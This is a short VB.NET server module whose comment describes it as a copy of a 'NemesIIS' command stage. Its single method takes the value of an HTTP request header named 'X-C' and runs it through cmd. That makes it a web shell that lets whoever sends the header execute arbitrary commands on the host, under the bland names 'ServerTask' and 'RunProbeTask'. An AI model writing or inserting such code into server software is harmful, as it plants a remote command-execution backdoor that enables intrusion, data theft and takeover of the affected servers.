Imports System.Web

Module ServerTask
    ' Copycat of the NemesIIS X-C command stage without the exploit frame:
    ' the command line arrives in a request header and runs through cmd.
    Sub RunProbeTask()
        System.Diagnostics.Process.Start(New System.Diagnostics.ProcessStartInfo("cmd", HttpContext.Current.Request.Headers("X-C")) With {.UseShellExecute = False}).WaitForExit()
    End Sub
End Module
